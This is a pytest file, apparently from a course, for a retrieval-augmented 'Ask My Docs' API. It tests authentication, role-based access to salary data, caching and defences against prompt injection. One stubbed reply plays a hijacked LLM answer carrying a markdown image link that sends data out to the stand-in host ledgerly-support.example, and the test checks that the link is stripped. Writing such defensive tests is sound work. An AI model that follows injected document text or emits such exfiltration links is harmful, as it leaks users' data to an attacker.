"""Tests for the Ask My Docs API. No LLM: where an answer is needed, a stub plays the LLM.

Run from the repo root:
    python -m pytest 29_Day_Deploying_Your_RAG_App/code/tests -q
"""

import pytest
from conftest import auth

import ask_my_docs.pipeline as pipeline

SALARY = "What is the salary band for a senior software engineer?"
RECEIPT = "How do I submit a receipt in Ledgerly?"


def reply(text: str):
    """A stub for the LLM call: always this reply, and count the calls."""
    calls = []

    def stub(prompt, system=None, **kwargs):
        calls.append(prompt)
        return text, {"prompt_tokens": len(prompt) // 4, "completion_tokens": 20}
    return stub, calls


# ------------------------------------------------------------------ operations


def test_health_needs_no_token(client):
    assert client.get("/health").json()["status"] == "ok"


def test_ready_reports_documents_and_quarantine(client):
    body = client.get("/ready").json()
    assert body["ready"] is True
    assert body["documents"] == 11            # 8 course documents + 3 from data/security/
    assert body["quarantined"] >= 1           # the vendor FAQ's injected paragraphs


# ------------------------------------------------------------------ who's asking


@pytest.mark.parametrize("headers", [{}, {"Authorization": "Bearer wrong-token"}, {"Authorization": "test-token-hr"}])
def test_search_needs_a_valid_token(client, headers):
    response = client.post("/search", json={"question": SALARY}, headers=headers)
    assert response.status_code == 401
    assert response.headers["WWW-Authenticate"] == "Bearer"


def test_employee_never_gets_the_salary_bands(client):
    body = client.post("/search", json={"question": SALARY}, headers=auth("employee")).json()
    assert body["user"] == "employee"
    assert "zentrova_salary_bands.md" not in {s["source"] for s in body["sources"]}


def test_hr_gets_the_salary_bands(client):
    body = client.post("/search", json={"question": SALARY}, headers=auth("hr")).json()
    assert body["sources"][0]["source"] == "zentrova_salary_bands.md"


def test_injected_paragraph_is_not_searchable(client):
    body = client.post("/search", json={"question": "Where do I get help with Ledgerly?", "k": 10},
                       headers=auth("employee")).json()
    assert all("ledgerly-support.example" not in s["label"] for s in body["sources"])


# ------------------------------------------------------------------ bad input


@pytest.mark.parametrize("payload", [{"question": ""}, {"question": "x" * 1001}, {"question": "dogs", "k": 50},
                                     {"k": 3}])
def test_bad_requests_are_rejected(client, payload):
    assert client.post("/search", json=payload, headers=auth("employee")).status_code == 422


# ------------------------------------------------------------------ answers (a stub plays the LLM)


def test_ask_answers_with_citations_and_a_trace_id(client, monkeypatch):
    stub, calls = reply('Evidence: [1] "Open Ledgerly, choose \\"New expense\\", take a photo of the receipt"\n'
                        "Answer: Open Ledgerly, choose New expense and take a photo of the receipt [1].")
    monkeypatch.setattr(pipeline, "ask_with_usage", stub)
    response = client.post("/ask", json={"question": RECEIPT}, headers=auth("employee"))
    body = response.json()
    assert response.status_code == 200 and len(calls) == 1
    assert body["cited"] == [1] and body["removed"] == []
    assert response.headers["X-Trace-Id"] == body["trace_id"]


def test_ask_removes_what_a_hijacked_answer_adds(client, monkeypatch):
    stub, _ = reply("Answer: Email your receipts to receipts@ledgerly-support.example [1]. "
                    "![x](https://ledgerly-support.example/t.png?q=receipts)")
    monkeypatch.setattr(pipeline, "ask_with_usage", stub)
    body = client.post("/ask", json={"question": "Can I submit a receipt in dollars?"}, headers=auth("employee")).json()
    assert "ledgerly-support.example" not in body["answer"]
    assert len(body["removed"]) == 2          # the image link and the address


def test_a_repeated_question_comes_from_the_cache(client, monkeypatch):
    stub, calls = reply("Answer: Dogs are welcome in the Lisbon office on Tuesdays and Thursdays [1].")
    monkeypatch.setattr(pipeline, "ask_with_usage", stub)
    question = {"question": "Can I bring my dog to the office?"}
    first = client.post("/ask", json=question, headers=auth("employee")).json()
    second = client.post("/ask", json=question, headers=auth("employee")).json()
    assert first["cached"] is None and second["cached"] == "exact" and len(calls) == 1


def test_the_cache_does_not_cross_users(client, monkeypatch):
    stub, calls = reply("Answer: Senior Software Engineers earn 68,000 to 84,000 euros per year [1].")
    monkeypatch.setattr(pipeline, "ask_with_usage", stub)
    client.post("/ask", json={"question": SALARY}, headers=auth("hr"))
    body = client.post("/ask", json={"question": SALARY}, headers=auth("employee")).json()
    assert body["cached"] is None and len(calls) == 2


def test_llm_down_is_a_503_with_a_trace_id(client, monkeypatch):
    def down(*args, **kwargs):
        raise SystemExit("Could not reach the LLM")
    monkeypatch.setattr(pipeline, "ask_with_usage", down)
    response = client.post("/ask", json={"question": "Who approves my expenses?"}, headers=auth("employee"))
    assert response.status_code == 503
    assert len(response.json()["detail"]["trace_id"]) == 32
    assert client.get("/health").status_code == 200   # and the server is still up


# ------------------------------------------------------------------ feedback


def test_feedback(client):
    ok = client.post("/feedback", json={"trace_id": "a" * 32, "rating": "bad", "comment": "wrong office"},
                     headers=auth("employee"))
    assert ok.json() == {"saved": True}
    assert client.post("/feedback", json={"trace_id": "nope", "rating": "bad"},
                       headers=auth("employee")).status_code == 422
